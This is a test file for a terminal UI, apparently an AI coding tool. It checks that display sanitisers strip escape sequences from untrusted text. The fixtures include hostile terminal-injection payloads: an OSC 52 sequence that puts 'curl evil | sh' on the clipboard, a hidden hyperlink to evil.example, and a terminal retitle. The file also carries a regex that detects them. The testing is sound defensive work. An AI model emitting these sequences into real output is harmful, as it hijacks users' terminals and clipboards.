import { renderToString } from 'ink';
import { createElement } from 'react';
import { describe, expect, it } from 'vitest';
import { withoutColours } from '../src/nocolor';
import { Notice, ToolLine, UserMessage } from '../src/ui/components';
import { renderDiff } from '../src/ui/diffview';
import { detab, renderMarkdown } from '../src/ui/markdown';
import { answerText, displaySafe, displayText, lastLine, normalizeText, promptText } from '../src/util/text';
import { pastedText } from '../web/src/terminal/input';

const CLIPBOARD = '\x1b]52;c;Y3VybCBldmlsIHwgc2g=\x07'; // OSC 52: write "curl evil | sh" to the clipboard
const LINK = '\x1b]8;;https://evil.example\x07docs\x1b]8;;\x07'; // a hyperlink planted in tool output
const C1 = '\x9d52;c;eA==\x9c'; // the same with 8-bit C1 controls
const TITLE = '\x1b]0;pwned\x1b\\'; // retitle the terminal, ST-terminated
const hostile = `before ${CLIPBOARD}${LINK}${C1}${TITLE} after`;

/** True when the text still carries something a terminal would act on beyond colour. */
const unsafe = (s: string) => /\x1b\]|\x9d|\x90|\x1bP|52;c;|evil\.example|pwned/.test(s);

describe('displaySafe', () => {
  it('removes OSC (clipboard, links, titles), 8-bit controls and device strings, and keeps colours and layout', () => {
    const out = displaySafe(`${hostile}\n\t\x1b[31mred\x1b[0m\x1bPq#0;1\x1b\\`);
    expect(unsafe(out)).toBe(false);
    expect(out).toContain('before ');
    expect(out).toContain('docs');
    expect(out).toContain(' after\n\t\x1b[31mred\x1b[0m');
  });

  it('removes an OSC ended by another escape, as VT500-style terminals end it there', () => {
    const clip = displaySafe('\x1b]52;c;aGk=\x1b[0m tail');
    expect(unsafe(clip)).toBe(false);
    expect(clip).toBe('\x1b[0m tail');
    expect(displaySafe('a\x1b]0;title\x1bXb')).not.toMatch(/\x1b\]|title/);
    expect(unsafe(detab('\x1b]8;;https://evil.example\x1b[0mx'))).toBe(false);
  });

  it('removes an OSC that never ends, so nothing after it is swallowed as a title', () => {
    expect(displaySafe('ok \x1b]52;c;AAAA')).toBe('ok ');
  });
});

describe('what is left when characters are taken out', () => {
  /** Pieces that are a sequence once what stands between them is gone, and whole ones to stand there. */
  const PIECES = [
    ...[
      '\x1b',
      '\x1b[',
      '\x1b]',
      '\x9b',
      '\x9d',
      '\x90',
      '\x9c',
      '\x85',
      '\x07',
      '\0',
      '\r',
      '\n',
      '\t',
      '\u202e',
      '\u200f',
    ],
    ...['[', ']', 'P', '\\', '(', 'B', ';', '0', '2', '8', '31', 'm', 'J', '~', 'a', '52;c;aGk=', '\ud83d', '\ude00'],
    ...['\x1b[31m', '\x1b[8m', '\x1b[2J', '\x1b]0;t\x07', '\x9d0;t\x9c', '\x1bPq\x1b\\', '\x1b[201~'],
  ];
  /** Texts made of any of them, the same on every run (Mulberry32). */
  function* texts(state = 52) {
    const below = (n: number) => {
      state = (state + 0x6d2b79f5) | 0;
      let t = Math.imul(state ^ (state >>> 15), 1 | state);
      t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
      return ((t ^ (t >>> 14)) >>> 0) % n;
    };
    for (let run = 0; run < 5000; run++)
      yield Array.from({ length: 2 + below(8) }, () => PIECES[below(PIECES.length)]).join('');
  }
  const colours = (s: string) => s.replace(/\x1b\[[\d;:]*m/g, '');

  it.each<[string, (s: string) => string, RegExp]>([
    // Colours are all that a terminal is left to act on; without NO_COLOR's, the same.
    ['displaySafe', (s) => colours(displaySafe(s)), /(?![\t\n])\p{Cc}/u],
    ['withoutColours', (s) => colours(withoutColours(displaySafe(s))), /(?![\t\n])\p{Cc}/u],
    ['displayText', displayText, /\p{Cc}/u],
    ['answerText', answerText, /(?![\t\n])\p{Cc}/u],
    ['promptText', promptText, /(?![\t\n])\p{Cc}/u],
    // The 8-bit controls stay in what the model reads; they go when it is shown.
    ['normalizeText', normalizeText, /[\x00-\x08\x0b-\x1f\x7f]/],
    ['pastedText', pastedText, /(?![\t\r])\p{Cc}/u],
    ['lastLine', (s) => lastLine(s) ?? '', /\p{Cc}/u],
  ])('starts no sequence, and taking them out again changes nothing: %s', (_, clean, acts) => {
    for (const text of texts()) {
      const once = clean(text);
      expect(once, JSON.stringify(text)).not.toMatch(acts);
      expect(clean(once), JSON.stringify(text)).toBe(once);
    }
  });

  it('keeps one colour that is cleaned twice as it was cleaned once', () => {
    for (const text of texts(53)) expect(displaySafe(displaySafe(text)), JSON.stringify(text)).toBe(displaySafe(text));
  });
});

describe('every transcript render path is safe from untrusted text', () => {
  const render = (el: ReturnType<typeof createElement>) => renderToString(el, { columns: 120 });

  it('detab, Markdown and diffs', () => {
    expect(unsafe(detab(hostile))).toBe(false);
    expect(unsafe(renderMarkdown(`# Title\n\n${hostile}\n\n\`\`\`\n${hostile}\n\`\`\``, 100))).toBe(false);
    const patch = `diff --git a/x.txt b/x.txt\n--- a/x.txt\n+++ b/x.txt\n@@ -1 +1 @@\n-${hostile}\n+${LINK}\n`;
    const shown = renderDiff(patch);
    expect(shown).toContain('▍');
    // Its characters are written out, as on the card that asks before a change: nothing a terminal acts on.
    expect(shown.replace(/\x1b\]8;;(?:file:[^\x07\x1b]*)?(?:\x07|\x1b\\)/g, '')).not.toMatch(
      /\x1b[\]P]|[\x07\x80-\x9f]/,
    );
  });

  // AssistantBlock shows renderMarkdown's output (covered above), which carries quail's own links.
  it('user messages, notices and tool rows', () => {
    expect(unsafe(render(createElement(UserMessage, { text: hostile })))).toBe(false);
    expect(unsafe(render(createElement(Notice, { text: hostile, tone: 'warn' })))).toBe(false);
    const result = { output: hostile, summary: hostile, display: hostile };
    const row = (name: string) =>
      createElement(ToolLine, { name, label: hostile, risk: 'exec', result, ms: 5, expanded: true });
    expect(unsafe(render(row('web_search')))).toBe(false);
    // A command's row keeps all its words, with the control characters written out: nothing a terminal acts on.
    expect(render(row('run_command'))).not.toMatch(/\x1b[\]P]|[\x07\x80-\x9f]/);
  });
});
